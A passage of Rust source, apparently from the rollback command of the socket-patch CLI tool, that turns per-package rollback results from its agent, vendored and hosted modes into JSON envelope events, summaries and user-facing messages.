/// carries (the human `--verbose` block keeps the snake_case labels of
/// [`verify_rollback_status_str`]).
fn verify_rollback_status_camel(status: &VerifyRollbackStatus) -> &'static str {
    match status {
        VerifyRollbackStatus::Ready => "ready",
        VerifyRollbackStatus::AlreadyOriginal => "alreadyOriginal",
        VerifyRollbackStatus::HashMismatch => "hashMismatch",
        VerifyRollbackStatus::NotFound => "notFound",
        VerifyRollbackStatus::MissingBlob => "missingBlob",
    }
}

/// The `errorCode` of a failed agent-leg result: the first blocking file's
/// verify status, else the generic `rollback_failed` (a write error, a
/// local-go redirect that could not be dropped).
fn rollback_failure_code(result: &RollbackResult) -> &'static str {
    result
        .files_verified
        .iter()
        .find_map(|f| match f.status {
            VerifyRollbackStatus::HashMismatch => Some("hash_mismatch"),
            VerifyRollbackStatus::NotFound => Some("file_not_found"),
            VerifyRollbackStatus::MissingBlob => Some("missing_blob"),
            VerifyRollbackStatus::Ready | VerifyRollbackStatus::AlreadyOriginal => None,
        })
        .unwrap_or("rollback_failed")
}

/// The event one agent-leg (in-place) result becomes: `rolledBack` (wet
/// restore; `files` = the restored files), `verified` (dry-run preview;
/// `files` = the files that would be restored), `skipped`
/// `already_original`, or `failed` with the blocking file's code. The
/// installed copy rides in `details.path`; a failure adds
/// `details.filesVerified` (per-file camelCase status + hashes).
///
/// `record` is the result's manifest record. A gem record that lists
/// files, none of which was looked at on the copy, is `skipped`
/// `not_in_platform_build`, wet or dry: none of them is part of the build
/// installed there (the JRuby build of a gem, see
/// `gem_ext::rollback_files`), so `apply` wrote nothing of the patch and
/// there is nothing to restore. That is not a record with no files.
fn agent_result_event(
    result: &RollbackResult,
    record: Option<&PatchRecord>,
    dry_run: bool,
) -> PatchEvent {
    let uuid = record.map(|record| record.uuid.as_str());
    let nothing_of_it_here = result.success
        && result.files_verified.is_empty()
        && result.files_rolled_back.is_empty()
        && record.is_some_and(|record| !record.files.is_empty())
        && Ecosystem::from_purl(&result.package_key) == Some(Ecosystem::Gem);
    let file = |path: &str| PatchEventFile {
        path: path.to_string(),
        verified: true,
        applied_via: None,
    };
    let mut details = serde_json::json!({ "path": result.package_path });
    let mut event = if !result.success {
        details["filesVerified"] = result
            .files_verified
            .iter()
            .map(|f| {
                serde_json::json!({
                    "file": f.file,
                    "status": verify_rollback_status_camel(&f.status),
                    "message": f.message,
                    "currentHash": f.current_hash,
                    "expectedHash": f.expected_hash,
                    "targetHash": f.target_hash,
                })
            })
            .collect();
        PatchEvent::new(PatchAction::Failed, result.package_key.clone()).with_error(
            rollback_failure_code(result),
            result.error.as_deref().unwrap_or("unknown error"),
        )
    } else if all_files_already_original(result) {
        PatchEvent::new(PatchAction::Skipped, result.package_key.clone()).with_reason(
            "already_original",
            "every file already matches its original (beforeHash) content",
        )
    } else if nothing_of_it_here {
        PatchEvent::new(PatchAction::Skipped, result.package_key.clone()).with_reason(
            socket_patch_core::patch::gem_ext::NOT_IN_BUILD_CODE,
            "none of the patch's files are part of the build of the gem installed here: \
             nothing of the patch was applied to it, so there is nothing to restore",
        )
    } else if dry_run {
        PatchEvent::new(PatchAction::Verified, result.package_key.clone()).with_files(
            result
                .files_verified
                .iter()
                .filter(|f| f.status == VerifyRollbackStatus::Ready)
                .map(|f| file(&f.file))
                .collect(),
        )
    } else if !result.files_rolled_back.is_empty() {
        PatchEvent::new(PatchAction::RolledBack, result.package_key.clone())
            .with_files(result.files_rolled_back.iter().map(|f| file(f)).collect())
    } else {
        // A successful wet result that restored nothing and is not
        // "already original": a patch record that lists no files.
        PatchEvent::new(PatchAction::Skipped, result.package_key.clone())
            .with_reason("no_files", "the patch record lists no files to restore")
    };
    if let Some(uuid) = uuid {
        event = event.with_uuid(uuid);
    }
    event.with_details(details)
}

/// The line under the not-installed warning for the `dropped` entries
/// whose manifest record the run removes (would remove, on a dry run).
/// "No installed package" can also be a copy the crawl did not reach
/// (another `--cwd`, a layout it does not know): with the record gone no
/// later `rollback` finds the patch, so the note says nothing was restored
/// and names the remedy that still works. `None` when no record is dropped.
fn format_not_installed_note(dropped: usize, dry_run: bool) -> Option<String> {
    let removed = match (dropped, dry_run) {
        (0, _) => return None,
        (1, false) => "it and its record was removed",
        (1, true) => "it and its record would be removed",
        (_, false) => "them and their records were removed",
        (_, true) => "them and their records would be removed",
    };
    let remedy = if dropped == 1 {
        "a copy this run did not find stays patched until the package is reinstalled"
    } else {
        "copies this run did not find stay patched until the packages are reinstalled"
    };
    Some(format!("Nothing was restored for {removed}: {remedy}."))
}

/// An in-scope manifest entry with no installed package: `skipped`
/// `package_not_installed` (apply's event, rollback-side). It never fails
/// the run — rollback exits 0 even when ALL in-scope targets land here
/// (see `RollbackOutcome` for the apply/rollback asymmetry).
fn not_installed_event(purl: &str, uuid: Option<&str>) -> PatchEvent {
    let event = PatchEvent::new(PatchAction::Skipped, purl).with_reason(
        "package_not_installed",
        "no installed package matches this manifest entry, so nothing was restored; \
         reinstall the package to restore a copy this run did not find",
    );
    match uuid {
        Some(uuid) => event.with_uuid(uuid),
        None => event,
    }
}

/// Per-package failure results for the pre-flight before-blob abort.
///
/// The abort fires before the rollback loop produces any per-package
/// results, so without these the `--json` envelope claimed
/// `summary.failed: 0` with no events on an exit-1 run — contentless and
/// self-contradictory, and `--json` mutes the stderr explanation the
/// human path gets. One failed result (a `failed` `missing_blob` event)
/// per affected package keeps `summary.failed` meaning "packages that failed" (the same per-package
/// semantics as a mid-run failure) and names each missing blob hash plus
/// the re-run remedy in machine-readable form, using the
/// engine's own `missing_blob` verify vocabulary. `reason_for` renders
/// the per-hash diagnostic (offline gate vs. download failure).
fn missing_blob_abort_results(
    gate_manifest: &PatchManifest,
    missing_blobs: &HashSet<String>,
    all_packages: &HashMap<String, PathBuf>,
    reason_for: impl Fn(&str) -> String,
) -> Vec<RollbackResult> {
    // The manifest map is a HashMap — sort so the envelope is deterministic.
    let mut purls: Vec<&String> = gate_manifest.patches.keys().collect();
    purls.sort();
    let mut results = Vec::new();
    for purl in purls {
        let patch = &gate_manifest.patches[purl];
        let mut files: Vec<(&String, &PatchFileInfo)> = patch
            .files
            .iter()
            .filter(|(_, info)| {
                // Empty beforeHash is the created-by-patch sentinel: no
                // blob backs it, so it can never be "missing".
                !info.before_hash.is_empty() && missing_blobs.contains(&info.before_hash)
            })
            .collect();
        if files.is_empty() {
            continue;
        }
        files.sort_by(|a, b| a.0.cmp(b.0));
        let files_verified: Vec<VerifyRollbackResult> = files
            .iter()
            .map(|(file, info)| VerifyRollbackResult {
                file: (*file).clone(),
                status: VerifyRollbackStatus::MissingBlob,
                message: Some(reason_for(&info.before_hash)),
                current_hash: None,
                expected_hash: None,
                target_hash: Some(info.before_hash.clone()),
            })
            .collect();
        // The engine's own first-blocking-file error constructor, so this
        // synthesized abort is byte-identical to a mid-run missing-blob
        // failure.
        let first = &files_verified[0];
        let error = cannot_rollback_error(
            &first.file,
            first
                .message
                .as_deref()
                .expect("message is set for every synthesized entry above"),
        );
        results.push(RollbackResult {
            package_key: purl.clone(),
            // The gate feeds only attempted (crawler-discovered) targets
            // here, so a path is always present; the empty-string fallback
            // is defensive against that invariant breaking upstream.
            package_path: all_packages
                .get(purl)
                .map(|p| p.display().to_string())
                .unwrap_or_default(),
            success: false,
            files_verified,
            files_rolled_back: Vec::new(),
            error: Some(error),
            sidecar: None,
        });
    }
    results
}

/// Rollback's `--json` failure document: a full envelope with
/// `status: "error"`, empty `events`, a zero `summary` and `error: {code,
/// message}`.
fn error_envelope(dry_run: bool, err: EnvelopeError) -> Envelope {
    let mut env = Envelope::new(EnvelopeCommand::Rollback);
    env.dry_run = dry_run;
    env.mark_error(err);
    env
}

/// The `vendor_ledger_missing` refusal for lockfile references into
/// `.socket/vendor/<eco>/<uuid>/` (in the `--ecosystems` scope) that no
/// entry of `state` owns, or `None` when every reference is ledgered.
async fn unledgered_vendor_wiring(
    common: &crate::args::GlobalArgs,
    ledger_root: &Path,
    state: &VendorState,
) -> Option<String> {
    let mut dirs: Vec<String> =
        crate::commands::vendored_backend::repair::unledgered_vendor_references(ledger_root, state)
            .await
            .into_iter()
            // An entry that carries the uuid under another ecosystem (an
            // unknown backend, a hand edit) still owns it: its own revert
            // reports what is wrong with it.
            .filter(|(eco, uuid, _)| {
                crate::commands::vendor::ecosystem_in_scope(common, eco)
                    && !state.entries.values().any(|e| e.uuid == *uuid)
            })
            .map(|(eco, uuid, _)| format!(".socket/vendor/{eco}/{uuid}/"))
            .collect();
    if dirs.is_empty() {
        return None;
    }
    dirs.sort();
    Some(format!(
        "lockfiles reference {}, which the vendor ledger (.socket/vendor/state.json) has no \
         entry for, so rollback cannot unwind them; {} and roll back, or return the \
         lockfiles to their pre-vendor versions",
        dirs.join(", "),
        crate::commands::vendor_orphans::UNLEDGERED_WIRING_REMEDY,
    ))
}

/// Report a top-level rollback error: the error envelope on `--json`
/// (message verbatim), an `Error:` stderr line otherwise. Errors print even
/// under --silent ("errors only", never "nothing").
/// The line for a rollback that found a manifest with no patch in it and
/// no patch of another mode: the same words as a project with no manifest
/// at all, since both mean there is nothing to roll back.
fn no_patches_left(common: &GlobalArgs) -> String {
    crate::ui::no_patches_message("roll back", common)
}

fn emit_rollback_error(json: bool, dry_run: bool, code: &str, msg: &str) {
    if json {
        println!(
            "{}",
            error_envelope(dry_run, EnvelopeError::new(code, msg)).to_pretty_json()
        );
    } else {
        eprintln!("Error: {}", crate::ui::sentence_case(msg));
    }
}

/// What the vendored leg did. Keys are LEDGER keys (which may differ from
/// manifest purls in qualifier spelling); each list feeds one envelope
/// array.
#[derive(Default)]
struct VendoredLegOutcome {
    /// Reverted: lockfile unwired, artifact deleted, ledger entry dropped
    /// (previewed on dry-run).
    reverted: Vec<String>,
    /// `--preserve-state`: lockfile unwired, artifact + ledger entry kept.
    preserved: Vec<String>,
    /// Drift-keeps: the backend refused to touch a drifted lock; entry,
    /// artifact, and manifest record all stay (exit 1 — the system is
    /// still patched).
    kept: Vec<(String, String)>,
    /// `(key, errorCode, error)`: `vendor_revert_failed`, or
    /// `vendor_state_write_failed` when the revert landed but the ledger
    /// could not be saved.
    failed: Vec<(String, &'static str, String)>,
    warnings: Vec<(String, String)>,
    /// The gems (ledger keys) with no installed copy left on the patched
    /// build, brought back to the upstream one or found to be it already:
    /// nothing of theirs is left for a reinstall.
    upstream_installs: std::collections::BTreeSet<String>,
    /// `removed` / `vendor_orphan_removed` events for the orphan uuid
    /// dirs (no ledger entry) swept, also on dry-run.
    orphans_removed: Vec<PatchEvent>,
}

/// Unwire the in-scope vendored entries. `preserve` keeps artifacts and
/// ledger entries (only the lockfile wiring is restored); otherwise a
/// clean revert drops the entry and saves the ledger per purl.
async fn run_vendored_leg(
    common: &GlobalArgs,
    keys: &[String],
    state: &mut VendorState,
    preserve: bool,
) -> VendoredLegOutcome {
    let mut out = VendoredLegOutcome::default();
    let opts = RevertOpts {
        dry_run: common.dry_run,
        keep_artifact: preserve,
    };
    let loud = !common.json && !common.silent;
    let backend = VendoredBackend::new(common, None);
    let reverted = backend.revert(keys, state, opts, false).await;
    for (_, w) in backend.go_undo_warnings(&reverted).await {
        if loud {
            eprintln!("Warning: {}", w.detail);
        }
        out.warnings.push((w.code.to_string(), w.detail));
    }
    for RevertedEntry {
        key,
        warnings,
        progress,
        gem_install_upstream,
        step,
        ..
    } in reverted
    {
        if gem_install_upstream {
            out.upstream_installs.insert(key.clone());
        }
        for w in &warnings {
            if loud {
                eprintln!("Warning: {}", w.detail);
            }
            out.warnings.push((w.code.to_string(), w.detail.clone()));
        }
        match step {
            VendorRevertStep::Missing => {}
            VendorRevertStep::Failed(why) => {
                // Errors print even under --silent.
                if !common.json {
                    eprintln!("Error: Failed to revert vendoring for {key}: {why}");
                }
                out.failed.push((key, "vendor_revert_failed", why));
            }
            VendorRevertStep::Kept(KeepCause::Drift) => out.kept.push((
                key,
                "lockfile wiring drifted; vendored state left untouched".to_string(),
            )),
            VendorRevertStep::Kept(cause) => out.kept.push((
                key,
                format!(
                    "{}; vendored state kept — {}",
                    cause.reason(),
                    cause.remedy("roll back again")
                ),
            )),
            VendorRevertStep::WouldRevert if preserve => {
                if loud {
                    println!("Would unwire vendoring for {key} (artifact preserved)");
                }
                out.preserved.push(key);
            }
            VendorRevertStep::WouldRevert => {
                if loud {
                    println!("Would revert vendoring for {key}");
                }
                out.reverted.push(key);
            }
            VendorRevertStep::Preserved => {
                if loud {
                    println!("Unwired vendoring for {key} (artifact preserved)");
                }
                out.preserved.push(key);
            }
            VendorRevertStep::Reverted => {
                if loud {
                    println!("Reverted vendoring for {key}");
                }
                out.reverted.push(key);
            }
            VendorRevertStep::LedgerWriteFailed(e) => {
                let why = format!("vendor ledger write failed: {e}");
                // Errors print even under --silent: this drives exit 1.
                if !common.json {
                    eprintln!("Error: Failed to revert vendoring for {key}: {why}");
                }
                out.failed.push((key, "vendor_state_write_failed", why));
            }
        }
        if loud {
            for line in &progress {
                println!("{line}");
            }
        }
    }
    out
}

/// Why a global run leaves a copy to the project's vendor ledger (#489): the
/// `skipped` / `vendored` event detail `rollback -g` and `remove -g` share.
pub(crate) const PROJECT_OWNED_INSTALL: &str =
    "the project's own install, managed by `socket-patch vendor`: the global packages \
     folder is where the project restores it, so a global run leaves it patched";

/// The human `[skip]` lines for the copies a global run left to the
/// project's vendor ledger (#489); nothing in project scope, where the
/// vendored leg reports each entry.
pub(crate) fn print_project_owned(common: &GlobalArgs, purls: &[String]) {
    if crate::commands::project_state_in_scope(common) || common.silent {
        return;
    }
    for purl in purls {
        println!("  [skip] {purl} (vendored: {PROJECT_OWNED_INSTALL})");
    }
}

/// Everything the main rollback run reports, for [`build_rollback_envelope`].
struct RollbackReport<'a> {
    dry_run: bool,
    /// Whether the run leaves the system unpatched: false drives exit 1 and
    /// at least `partialFailure`.
    success: bool,
    manifest: &'a PatchManifest,
    results: &'a [RollbackResult],
    not_installed: &'a [String],
    /// The `skipped` `unsupported_ecosystem` events: in-scope manifest
    /// entries of an ecosystem this CLI has no crawler for (kept).
    unsupported_skips: &'a [PatchEvent],
    /// In-scope manifest keys that are not purls, with why (`failed`
    /// `invalid_purl`; kept).
    invalid_keys: &'a [(String, String)],
    /// Manifest entries a global run left to the project's vendor ledger:
    /// the project's own NuGet install (#489).
    project_owned: &'a [String],
    vendored: &'a VendoredLegOutcome,
    vendor_entries: &'a [(String, socket_patch_core::vendor::VendorEntry)],
    hosted: &'a HostedLegOutcome,
    hosted_pins: &'a [HostedPin],
    /// An unscoped run's contested hosted wiring (`hosted_wiring_contested`).
    contested: Option<&'a str>,
    /// Manifest entries the run dropped (would drop, on a dry run).
    removed: &'a [String],
    gc: Option<GcReport>,
    warnings: &'a [(String, String)],
    paths: &'a [String],
}

/// Rollback's `--json` envelope (v5.0): one event per outcome across the
/// three legs plus the manifest cleanup, `summary` counted from them.
///
/// * agent leg: [`agent_result_event`] per installed copy, then one
///   `skipped` `package_not_installed` per in-scope entry with no copy;
/// * vendored leg (`details.mode: "vendored"`): reverted / preserved
///   entries are `rolledBack` (`verified` on a dry run; preserved adds
///   `details.preserved: true`), drift-keeps `failed` `vendor_revert_kept`,
///   failures `failed` with their code;
/// * hosted leg (`details.mode: "hosted"`): restored pins `rolledBack`
///   (`verified`), refusals `failed` `hosted_restore_refused`, a lockfile
///   write failure an artifact-level `failed` `hosted_write_failed`,
///   contested wiring an artifact-level `failed` `hosted_wiring_contested`;
/// * manifest cleanup: each dropped entry is `removed` (`verified` on a dry
///   run) with `details.manifest: true`.
///
/// Status: `success` iff `report.success`; a failure with nothing restored,
/// restorable, already original or not installed is `error`
/// `rollback_failed` (#1066); anything else is `partialFailure`.
fn build_rollback_envelope(report: &RollbackReport<'_>) -> Envelope {
    let dry_run = report.dry_run;
    let mut env = Envelope::new(EnvelopeCommand::Rollback);
    env.dry_run = dry_run;
    let restored = if dry_run {
        PatchAction::Verified
    } else {
        PatchAction::RolledBack
    };
    let with_uuid = |event: PatchEvent, uuid: Option<&str>| match uuid {
        Some(uuid) => event.with_uuid(uuid),
        None => event,
    };

    // ── agent leg ──
    let manifest_uuid = |purl: &str| report.manifest.patches.get(purl).map(|p| p.uuid.as_str());
    for result in report.results {
        env.record(agent_result_event(
            result,
            report.manifest.patches.get(&result.package_key),
            dry_run,
        ));
        if let Some(sidecar) = &result.sidecar {
            env.sidecars.push(sidecar.clone());
        }
    }
    for purl in report.not_installed {
        env.record(not_installed_event(purl, manifest_uuid(purl)));
    }
    for event in report.unsupported_skips {
        let uuid = event.purl.as_deref().and_then(manifest_uuid);
        env.record(with_uuid(event.clone(), uuid));
    }
    for (key, why) in report.invalid_keys {
        env.record(with_uuid(
            PatchEvent::new(PatchAction::Failed, key.as_str())
                .with_error(UnsupportedKey::NotAPurl.code(), why.clone()),
            manifest_uuid(key),
        ));
    }
    for purl in report.project_owned {
        env.record(with_uuid(
            PatchEvent::new(PatchAction::Skipped, purl.as_str())
                .with_reason("vendored", PROJECT_OWNED_INSTALL),
            manifest_uuid(purl),
        ));
    }

    // ── vendored leg ──
    let vendored = |details: serde_json::Value| {
        let mut d = serde_json::json!({ "mode": "vendored" });
        if let (Some(d), Some(extra)) = (d.as_object_mut(), details.as_object()) {
            d.extend(extra.clone());
        }
        d
    };
    let vendor_uuid = |key: &str| {
        report
            .vendor_entries
            .iter()
            .find(|(k, _)| k == key)
            .map(|(_, e)| e.uuid.as_str())
    };
    let leg = report.vendored;
    for key in &leg.reverted {
        env.record(with_uuid(
            PatchEvent::new(restored, key.clone()).with_details(vendored(serde_json::json!({}))),
            vendor_uuid(key),
        ));
    }
    for key in &leg.preserved {
        env.record(with_uuid(
            PatchEvent::new(restored, key.clone())
                .with_details(vendored(serde_json::json!({ "preserved": true }))),
            vendor_uuid(key),
        ));
    }
    for (key, reason) in &leg.kept {
        env.record(with_uuid(
            PatchEvent::new(PatchAction::Failed, key.clone())
                .with_error("vendor_revert_kept", reason.clone())
                .with_details(vendored(serde_json::json!({}))),
            vendor_uuid(key),
        ));
    }
    for (key, code, error) in &leg.failed {
        env.record(with_uuid(
            PatchEvent::new(PatchAction::Failed, key.clone())
                .with_error(*code, error.clone())
                .with_details(vendored(serde_json::json!({}))),
            vendor_uuid(key),
        ));
    }
    // Swept orphan dirs are `removed` on a dry run too (as in
    // `vendor --revert`): `verified` would read as a vendored restore.
    for event in &leg.orphans_removed {
        env.record(event.clone().with_details(vendored(serde_json::json!({}))));
    }

    // ── hosted leg ──
    let hosted = || serde_json::json!({ "mode": crate::commands::HOSTED_MODE_LABEL });
    let pin_uuid = |purl: &str| {
        report
            .hosted_pins
            .iter()
            .find(|pin| pin.purl == purl)
            .map(|pin| pin.uuid.as_str())
    };
    let leg = report.hosted;
    for purl in &leg.reverted {
        env.record(with_uuid(
            PatchEvent::new(restored, purl.clone()).with_details(hosted()),
            pin_uuid(purl),
        ));
    }
    for (purl, error) in &leg.failed {
        let event = if purl == WRITE_FAILURE_KEY {
            PatchEvent::artifact(PatchAction::Failed)
                .with_error("hosted_write_failed", error.clone())
        } else {
            with_uuid(
                PatchEvent::new(PatchAction::Failed, purl.clone())
                    .with_error("hosted_restore_refused", error.clone()),
                pin_uuid(purl),
            )
        };
        env.record(event.with_details(hosted()));
    }
    if let Some(refusal) = report.contested {
        env.record(
            PatchEvent::artifact(PatchAction::Failed)
                .with_error("hosted_wiring_contested", refusal)
                .with_details(hosted()),
        );
    }

    // ── manifest cleanup ──
    let removal = if dry_run {
        PatchAction::Verified
    } else {
        PatchAction::Removed
    };
    for purl in report.removed {
        env.record(with_uuid(
            PatchEvent::new(removal, purl.clone())
                .with_details(serde_json::json!({ "manifest": true })),
            manifest_uuid(purl),
        ));
    }

    if let Some(gc) = report.gc {
        env.set_gc(gc);
    }
    for (code, detail) in report.warnings {
        env.warn(code.clone(), detail.clone());
    }
    env.set_extra(
        "hosted",
        serde_json::json!({ "editedFiles": report.hosted.edited_files.len() }),
    );
    env.set_extra("paths", serde_json::json!(report.paths));

    // ── status ──
    if !report.success {
        // Run-level failures (a corrupt vendor ledger, a failed manifest
        // write) carry no event but still leave the system patched.
        env.mark_partial_failure();
        let s = &env.summary;
        let reached_unpatched = s.rolled_back > 0
            || s.verified > 0
            || env.events.iter().any(|e| {
                e.action == PatchAction::Skipped
                    && matches!(
                        e.error_code.as_deref(),
                        Some("already_original" | "package_not_installed")
                    )
            });
        if s.failed > 0 && !reached_unpatched {
            let message = format!(
                "nothing was rolled back: {}",
                plural(s.failed as usize, "patch failed", "patches failed")
            );
            env.mark_error(EnvelopeError::new("rollback_failed", message));
        }
    } else {
        debug_assert_eq!(
            env.status,
            Status::Success,
            "a failed event on a success run"
        );
    }
    env
}

/// Delete a pre-v5 hosted ledger once no hosted pin is left for it to
/// describe (v5 never writes it; it is read only for migration). A wet run
/// only; a failure is a warning (the file is inert).
pub(crate) async fn retire_legacy_redirect_ledger(common: &GlobalArgs) -> Option<(String, String)> {
    // The manifest's project's ledger and lockfiles (#745).
    let rooted = common.at_project_root();
    let common: &GlobalArgs = &rooted;
    let path = common
        .cwd
        .join(socket_patch_core::patch::redirect::REDIRECT_STATE_REL);
    if common.dry_run
        || !crate::commands::project_state_in_scope(common)
        || tokio::fs::symlink_metadata(&path).await.is_err()
    {
        return None;
    }
    let remaining = crate::commands::discover_wiring(common, &common.cwd).await;
    if !HostedPin::all(&remaining).is_empty() {
        return None;
    }
    // The emptied `.socket/vendor/` goes with it; the apply lock's drop
    // prunes an emptied `.socket/` itself.
    let stop = common.cwd.join(socket_patch_core::constants::SOCKET_DIR);
    match socket_patch_core::utils::socket_dir::remove_file_and_prune(&path, &stop).await {
        Ok(()) => None,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
        Err(e) => Some((
            "legacy_redirect_ledger_kept".to_string(),
            format!(
                "could not delete the pre-v5 hosted ledger {}: {e}",
                socket_patch_core::patch::redirect::REDIRECT_STATE_REL
            ),
        )),
    }
}

/// Whether `--cwd` holds nothing a rollback would undo or refuse around:
/// no patch in any store, no pre-v5 hosted ledger to retire, and no
/// lockfile still wired to a vendored artifact its ledger lost.
async fn nothing_to_roll_back_here(common: &GlobalArgs) -> bool {
    if crate::commands::projects_below::cwd_is_patched(common).await {
        return false;
    }
    let root = common.project_root();
    let legacy = root.join(socket_patch_core::patch::redirect::REDIRECT_STATE_REL);
    tokio::fs::symlink_metadata(&legacy).await.is_err()
        && crate::commands::vendored_backend::repair::scan_vendor_references(&root)
            .await
            .is_empty()
}

/// ` --preserve-state` when the run was given it: part of the command a
/// message tells the user to run in another directory.
fn preserve_state_flag(args: &RollbackArgs) -> &'static str {
    if args.preserve_state {
        " --preserve-state"
    } else {
        ""
    }
}

/// What a single-project run says about the patched project directories
/// below `--cwd` (see [`run`]).
#[derive(Default)]
struct BelowNotes {
    /// For a run that finds nothing to roll back at `--cwd` (no patch, or
    /// none its target matches): how to say which directories below hold
    /// one.
    unmatched: Unmatched,
    /// The directories the run left alone, as warnings of the run.
    left: Vec<(String, String)>,
    /// The project directories a preview over several has already
    /// previewed without a failure ([`roll_back_projects`]).
    previewed: Vec<PathBuf>,
    /// The hosted Bundler pins the project held when a run over several
    /// began ([`earlier_gem_pins`]).
    earlier_gem_pins: Vec<socket_patch_core::vex::discover::PatchedRef>,
}

/// Where a run that found nothing at `--cwd` gets its advice from.
#[derive(Default)]
enum Unmatched {
    /// Nothing to say.
    #[default]
    None,
    /// The directories were already searched.
    Ready(crate::commands::projects_below::Advice),
    /// Search them only now: a run whose target matches at `--cwd` never
    /// walks the checkout. `command` is the run to advise (this one, flags
    /// included) and `targets` its identifiers.
    Search {
        command: String,
        targets: Vec<String>,
    },
}

impl BelowNotes {
    /// The advice for a run that found nothing at `--cwd`: a human run
    /// prints it below its error, `--json` carries its `warnings()`.
    async fn unmatched(&self, common: &GlobalArgs) -> crate::commands::projects_below::Advice {
        use crate::commands::projects_below::{patched, Depth, Work};
        match &self.unmatched {
            Unmatched::None => Default::default(),
            Unmatched::Ready(advice) => advice.clone(),
            Unmatched::Search { command, targets } => {
                if common.silent && !common.json {
                    return Default::default();
                }
                let below = patched(common, Depth::All).await;
                if !common.json {
                    below.print_notes();
                }
                below.advice(common, command, Work::Any, targets)
            }
        }
    }
}

/// Warning code: a rollback rolled back the project at `--cwd` and left
/// the patched project directories below it.
const PROJECTS_NOT_ROLLED_BACK: &str = "projects_not_rolled_back";

/// What a rollback event says about the run itself.
fn rollback_run(args: &RollbackArgs, rolled_back_count: usize) -> RollbackRun {
    RollbackRun {
        rolled_back_count,
        dry_run: args.common.dry_run,
        targeted: !args.targets.is_empty(),
    }
}

/// Telemetry for a rollback that ended before it reached a patch: a
/// manifest it could not read, a target that matched nothing. `code` is
/// the run's `--json` error code, which is what tells a mistyped target
/// from a patch that would not come off.
async fn track_unstarted(
    args: &RollbackArgs,
    code: &str,
    error: impl std::fmt::Display,
    telemetry: &TelemetryAuth,
) {
    track_patch_rollback_failed(code, error, rollback_run(args, 0), &[], telemetry).await;
}

/// The most patches a rollback's report hint names: past this the
/// command no longer fits a line, and the run was not about one patch.
const REPORT_HINT_MAX_PATCHES: usize = 3;

/// The line a rollback of a few named patches ends with at a terminal:
/// the `report` command for the patches it took off, ready to run. A
/// patch is usually rolled back because it broke something, and by then
/// the project no longer holds it, so only its UUID still names it.
///
/// `None` when the run took off no patch, or more than a line can name,
/// or one whose recorded id is not a UUID. A manifest's `uuid` is a
/// string a project file supplies: only a real UUID is ever printed as
/// part of a command to run, and `report` takes nothing else for a patch
/// the project no longer holds.
fn report_hint(patches: &[socket_patch_core::telemetry::PatchOutcome]) -> Option<String> {
    let mut uuids: Vec<&str> = Vec::new();
    for patch in patches.iter().filter(|p| p.outcome == "rolled_back") {
        if !socket_patch_core::utils::target::is_uuid_shaped(&patch.uuid) {
            return None;
        }
        if !uuids.contains(&patch.uuid.as_str()) {
            uuids.push(&patch.uuid);
        }
    }
    if uuids.is_empty() || uuids.len() > REPORT_HINT_MAX_PATCHES {
        return None;
    }
    Some(format!(
        "Did {} break something? Tell Socket: socket-patch report {} --message \"what happened\"",
        if uuids.len() == 1 {
            "this patch"
        } else {
            "one of these patches"
        },
        uuids.join(" ")
    ))
}

/// The patches a rollback's events name, as its telemetry reports them.
/// The manifest cleanup's `removed` events are left out: they say a record
/// was dropped, and the patch's own event already says what happened to
/// the package.
fn reported_rollback_patches(env: &Envelope) -> Vec<socket_patch_core::telemetry::PatchOutcome> {
    crate::telemetry_outcomes::patch_outcomes_of(
        env.events.iter().filter(|event| {
            !event
                .details
                .as_ref()
                .and_then(|details| details.get("manifest"))
                .and_then(serde_json::Value::as_bool)
                .unwrap_or(false)
        }),
        MODE_AGENT,
    )
}

pub async fn run(args: RollbackArgs) -> i32 {
    use crate::commands::projects_below::{self, Depth, Work};
    apply_env_toggles(&args.common);
    let loud = !args.common.json && !args.common.silent;
    if !args.targets.is_empty() {
        // A target names a patch of one project, so the run stays the
        // single-project one it was. Where the target matches nothing at
        // `--cwd`, the error says which directories below hold a match and
        // the command to run there: this one, flags included.
        let targets: Vec<String> = args
            .targets
            .iter()
            .map(|t| crate::ui::shell_word(t))
            .collect();
        let notes = BelowNotes {
            unmatched: Unmatched::Search {
                command: format!(
                    "rollback {}{}",
                    targets.join(" "),
                    preserve_state_flag(&args)
                ),
                targets: args.targets.clone(),
            },
            ..BelowNotes::default()
        };
        return run_project(args, notes).await;
    }
    // What a bare `scan` patched from this directory, a bare `rollback`
    // undoes from it: the project at `--cwd` and the patched project
    // directories below it. With none below, this is the single-project
    // run it always was.
    let below = projects_below::patched(&args.common, Depth::All).await;
    if loud {
        below.print_notes();
    }
    if below.projects.is_empty() {
        return run_project(args, BelowNotes::default()).await;
    }
    // `--cwd` is one of the run's directories when it holds something to
    // undo itself.
    let here = !nothing_to_roll_back_here(&args.common).await;
    // A bare scan looks below `--cwd` only for a hosted or vendored
    // project (or a directory that is none yet); from an agent-mode
    // project, or one whose mode it cannot tell, it covers that project
    // alone, and so does its rollback.
    let scan_looks_below = !here || crate::commands::bare_scan_looks_below(&args.common).await;
    if !args.common.json && scan_looks_below {
        return roll_back_projects(args, below, here).await;
    }
    // One directory, the one at `--cwd`: `--json` reports on one project
    // directory, and an agent-mode project's run is the one it has always
    // been. The run names the directories it left.
    let command = format!(
        "rollback{}{}",
        if args.common.json { " --json" } else { "" },
        preserve_state_flag(&args)
    );
    if !here {
        let notes = BelowNotes {
            unmatched: Unmatched::Ready(below.advice(&args.common, &command, Work::Any, &[])),
            ..BelowNotes::default()
        };
        return run_project(args, notes).await;
    }
    let one = below.projects.len() == 1;
    let why = if args.common.json {
        "--json takes one project directory"
    } else {
        "a rollback from an agent-mode project covers that project alone, as a scan from it does"
    };
    let detail = format!(
        "{} {} Socket patches and {} not rolled back ({}): {why}. Run one rollback per \
         directory, e.g. `{}`",
        below.counted(),
        if one { "holds" } else { "hold" },
        if one { "was" } else { "were" },
        below.names(),
        below.projects[0].command(&args.common, &command),
    );
    let notes = BelowNotes {
        left: vec![(PROJECTS_NOT_ROLLED_BACK.to_string(), detail)],
        ..BelowNotes::default()
    };
    run_project(args, notes).await
}

/// Roll back each patched project directory as if it were `--cwd`, under
/// the heading `scan` printed for it: `--cwd` first when it is one of them
/// (`here`), then the directories in `below`, and no other; each to the
/// end whatever the one before it did. The exit code is the worst of the
/// runs. Never a `--json` run: that one reports on `--cwd` alone.
///
/// A Bundler project whose `Gemfile` loads another's with `eval_gemfile`
/// runs after that one ([`loaded_first`]): the hosted unwind leaves a gem
/// alone while a loaded manifest still gives it its patch source (#2907).
/// A preview writes nothing, so each directory's preview is told which
/// ones before it were previewed without a failure.
/// A run that writes reads each such project's hosted gem pins before the
